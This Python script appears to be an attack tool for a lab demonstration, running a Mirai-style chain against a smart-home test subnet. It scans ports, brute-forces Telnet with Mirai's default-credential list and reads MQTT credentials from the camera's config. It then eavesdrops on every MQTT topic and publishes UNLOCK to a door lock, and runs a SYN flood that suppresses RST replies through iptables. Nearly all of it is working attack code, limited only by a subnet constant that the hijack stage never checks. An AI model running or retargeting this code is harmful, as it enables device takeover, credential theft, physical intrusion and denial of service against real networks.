"""
Mirai-style attack chain against the ISOLATED lab network only (172.30.0.0/24).

  1. recon      - TCP port scan of the smart-home subnet (Mirai scans 23/2323 randomly)
  2. bruteforce - Telnet dictionary attack with entries taken from Mirai's public credential list
  3. hijack     - reads MQTT creds leaked by the camera, eavesdrops on '#', sends UNLOCK to the door
  4. flood      - short, rate-limited TCP SYN flood against the MQTT broker (DDoS phase)

Usage:
  python attacker.py serve             # HTTP API on :9000 (used by the presentation buttons)
  python attacker.py recon|bruteforce|hijack|flood|full

Hard-coded safety: every target must be inside 172.30.0.0/24, otherwise the script refuses.
"""
import ipaddress
import json
import os
import random
import re
import socket
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LAB_NET = ipaddress.ip_network("172.30.0.0/24")
MONITOR = (os.environ.get("MONITOR_HOST", "172.30.0.5"), 5005)
SELF_IP = "172.30.0.66"
HUB = "172.30.0.10"
_udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
_busy = threading.Lock()
STOP = threading.Event()  # set by POST /stop (the presentation's Reset) to abort a running stage
loot = {}  # what the attacker has learned so far


class Aborted(Exception):
    pass


def pause(seconds):
    """sleep that wakes up immediately when Reset is pressed"""
    if STOP.wait(seconds):
        raise Aborted


def check():
    if STOP.is_set():
        raise Aborted


def guard(ip):
    if ipaddress.ip_address(ip) not in LAB_NET:
        raise SystemExit(f"refusing to touch {ip}: outside the lab network")


def say(stage, msg, level="info", **extra):
    print(f"[{stage}] {msg}", flush=True)
    try:
        _udp.sendto(json.dumps({"type": "attack", "stage": stage, "msg": msg, "level": level, **extra}).encode(), MONITOR)
    except OSError:
        pass


# ------------------------------------------------------------------------- 1. recon
PORTS = [21, 22, 23, 80, 443, 554, 1883, 2323, 5683, 7547, 8080, 8883]


def recon():
    say("recon", "Scanning 172.30.0.0/24 for exposed IoT services (Mirai looks for 23/2323)...", "start")
    open_ports = {}

    def probe(ip, port):
        s = socket.socket()
        s.settimeout(0.4)
        try:
            if s.connect_ex((ip, port)) == 0:
                open_ports.setdefault(ip, []).append(port)
        finally:
            s.close()

    threads = []
    for host in range(2, 40):
        ip = f"172.30.0.{host}"
        if ip in (SELF_IP, "172.30.0.5"):
            continue
        guard(ip)
        check()
        for p in PORTS:
            t = threading.Thread(target=probe, args=(ip, p))
            t.start()
            threads.append(t)
        if len(threads) > 150:
            for t in threads:
                t.join()
            threads = []
    for t in threads:
        t.join()
    for ip, ports in sorted(open_ports.items()):
        say("recon", f"{ip} open: {sorted(ports)}", "found", target=ip)
    loot["open"] = open_ports
    telnet = sorted(ip for ip, p in open_ports.items() if 23 in p)
    loot["telnet"] = telnet
    say("recon", f"Telnet exposed on: {telnet or 'nothing'}", "done")
    return open_ports


# ------------------------------------------------------------------------- 2. bruteforce
# A subset of the credential table hard-coded in Mirai's scanner.c (public since Sept 2016)
MIRAI_CREDS = [
    ("root", "xc3511"), ("root", "admin"), ("admin", "admin"), ("root", "888888"), ("root", "xmhdipc"),
    ("root", "default"), ("root", "juantech"), ("root", "123456"), ("root", "54321"), ("support", "support"),
    ("root", ""), ("admin", "password"), ("root", "root"), ("root", "12345"), ("user", "user"),
    ("admin", ""), ("root", "pass"), ("admin", "admin1234"), ("root", "1111"), ("admin", "smcadmin"),
    ("root", "vizxv"), ("root", "666666"), ("root", "password"), ("root", "1234"), ("root", "klv123"),
]


def _recv_until(s, token, timeout=3.0):
    tokens = [t.encode() for t in (token if isinstance(token, (list, tuple)) else [token])]
    s.settimeout(timeout)
    buf = b""
    end = time.time() + timeout
    while not any(t in buf for t in tokens) and time.time() < end:
        try:
            chunk = s.recv(1024)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    return buf.decode(errors="replace")


def bruteforce(target=None):
    if target is None:
        found = loot.get("telnet")
        if found:
            target = found[0]
        else:
            target = "172.30.0.23"
            if "telnet" not in loot:
                say("bruteforce", "no recon results in memory - targeting the camera seen in an earlier scan", "info")
            else:
                say("bruteforce", "recon found no Telnet host - trying the camera seen in an earlier scan", "info")
    guard(target)
    say("bruteforce", f"Telnet dictionary attack on {target}:23 using Mirai's default-credential list", "start", target=target)
    for user, pwd in MIRAI_CREDS:
        check()
        try:
            s = socket.create_connection((target, 23), timeout=3)
        except OSError as e:
            say("bruteforce", f"connection to {target}:23 failed ({e.__class__.__name__}) - blocked?", "blocked", target=target)
            return None
        try:
            _recv_until(s, "login:")
            s.sendall(f"{user}\r\n".encode())
            _recv_until(s, "Password:")
            s.sendall(f"{pwd}\r\n".encode())
            resp = _recv_until(s, ["# ", "incorrect"], timeout=2.5)
            if "BusyBox" in resp or resp.rstrip().endswith("#"):
                say("bruteforce", f"SUCCESS  {user}:{pwd or '<empty>'}  -> root shell on the camera", "found", target=target)
                # Mirai's post-login checks, then loot the config
                for cmd in ("enable", "system", "shell", "sh", "/bin/busybox ECCHI"):
                    s.sendall(f"{cmd}\r\n".encode())
                    _recv_until(s, "#", timeout=1.0)
                s.sendall(b"ls /etc/config\r\n")
                _recv_until(s, "#", timeout=1.0)
                s.sendall(b"cat /etc/config/mqtt.conf\r\n")
                conf = _recv_until(s, "# ", timeout=2.0)
                m_user = re.search(r"mqtt_user=(\S+)", conf)
                m_pass = re.search(r"mqtt_pass=(\S+)", conf)
                if m_user and m_pass:
                    loot["mqtt"] = (m_user.group(1), m_pass.group(1))
                    say("bruteforce", f"Looted /etc/config/mqtt.conf -> MQTT creds {m_user.group(1)}:{m_pass.group(1)}", "found")
                s.sendall(b"exit\r\n")
                return user, pwd
            say("bruteforce", f"tried {user}:{pwd or '<empty>'} - incorrect", "try")
        except OSError as e:
            say("bruteforce", f"session error {e.__class__.__name__} - blocked?", "blocked")
            return None
        finally:
            s.close()
        pause(0.15)
    say("bruteforce", "dictionary exhausted - no luck", "done")
    return None


# ------------------------------------------------------------------------- 3. hijack (MQTT)
def hijack():
    import paho.mqtt.client as mqtt

    user, pwd = loot.get("mqtt", ("home", "S3cretHome!"))
    if "mqtt" not in loot:
        say("hijack", "No creds looted this run - trying the password leaked in an earlier campaign", "info")
    say("hijack", f"Connecting to broker {HUB}:1883 as '{user}' (plaintext MQTT, no TLS, no ACL)", "start", target=HUB)
    seen = []
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=f"bot-{random.randint(1000, 9999)}")
    c.username_pw_set(user, pwd)
    c.on_message = lambda cl, u, m: seen.append((m.topic, m.payload.decode(errors="replace")))
    try:
        c.connect(HUB, 1883, keepalive=10)
    except OSError as e:
        say("hijack", f"broker unreachable ({e.__class__.__name__}) - blocked?", "blocked")
        return
    c.loop_start()
    try:
        pause(0.5)
        c.subscribe("#")
        say("hijack", "Subscribed to '#' - eavesdropping on the whole house for 6 s...", "info")
        pause(6)
        topics = sorted({t for t, _ in seen})
        if not seen:
            say("hijack", "Nothing received - subscription was blocked", "blocked")
        for t in topics:
            last = [p for tt, p in seen if tt == t][-1]
            say("hijack", f"captured  {t} = {last[:60]}", "found")
        check()
        say("hijack", "Publishing  home/door/lock/set = UNLOCK", "info")
        c.publish("home/door/lock/set", "UNLOCK")
        c.publish("home/thermostat/set", "35")
        pause(1.5)
        say("hijack", "Door UNLOCK + thermostat 35 C sent", "done")
    finally:
        c.loop_stop()
        c.disconnect()


# ------------------------------------------------------------------------- 4. flood
def flood(target=HUB, port=1883, seconds=12, pps=2500):
    guard(target)
    from scapy.all import IP, TCP, conf  # noqa

    say("flood", f"SYN flood -> {target}:{port} for {seconds}s (~{pps} SYN/s, rate-limited lab version)", "start", target=target)
    # Our raw SYNs bypass the attacker's TCP stack, so when the broker answers SYN-ACK the attacker's
    # kernel would reply RST and free the broker's half-open slot. Real flooders suppress (or spoof
    # around) those RSTs so the victim keeps every half-open connection: we drop them at the source.
    rst_rule = ["OUTPUT", "-p", "tcp", "--tcp-flags", "RST", "RST", "-d", target, "--dport", str(port), "-j", "DROP"]
    subprocess.run(["iptables", "-I", *rst_rule], capture_output=True)
    s = conf.L3socket()
    sent, end = 0, time.time() + seconds
    pkts = [IP(src=SELF_IP, dst=target) / TCP(sport=random.randint(1024, 65000), dport=port, flags="S",
                                              seq=random.randint(0, 2**32 - 1)) for _ in range(2000)]
    last_report = time.time()
    try:
        while time.time() < end:
            check()
            t0 = time.time()
            for p in pkts[:pps // 10]:
                s.send(p)
                sent += 1
            random.shuffle(pkts)
            dt = time.time() - t0
            if dt < 0.1:
                pause(0.1 - dt)
            if time.time() - last_report > 2:
                say("flood", f"{sent} SYN packets sent", "info", sent=sent)
                last_report = time.time()
        say("flood", f"done - {sent} packets", "done", sent=sent)
    finally:
        s.close()
        subprocess.run(["iptables", "-D", *rst_rule], capture_output=True)


def full():
    recon()
    pause(2)
    bruteforce()
    pause(2)
    hijack()
    pause(2)
    flood()


ACTIONS = {"recon": recon, "bruteforce": bruteforce, "hijack": hijack, "flood": flood, "full": full}


def run_locked(name):
    if not _busy.acquire(blocking=False):
        say(name, "another attack is still running - wait", "info")
        return
    STOP.clear()
    try:
        ACTIONS[name]()
    except Aborted:
        say(name, "aborted by Reset", "done")
    except Exception as e:  # keep the API alive no matter what
        say(name, f"error: {e}", "error")
    finally:
        _busy.release()


class Api(BaseHTTPRequestHandler):
    def _reply(self, code, obj):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        name = self.path.strip("/")
        if name == "stop":  # Reset: abort the running stage and forget everything looted
            STOP.set()
            loot.clear()
            return self._reply(200, {"stopped": True})
        if name not in ACTIONS:
            return self._reply(404, {"error": "unknown attack"})
        threading.Thread(target=run_locked, args=(name,), daemon=True).start()
        self._reply(202, {"started": name})

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "serve"
    if cmd == "serve":
        print("attacker API on :9000", flush=True)
        ThreadingHTTPServer(("0.0.0.0", 9000), Api).serve_forever()
    elif cmd in ACTIONS:
        ACTIONS[cmd]()
    else:
        print(__doc__)
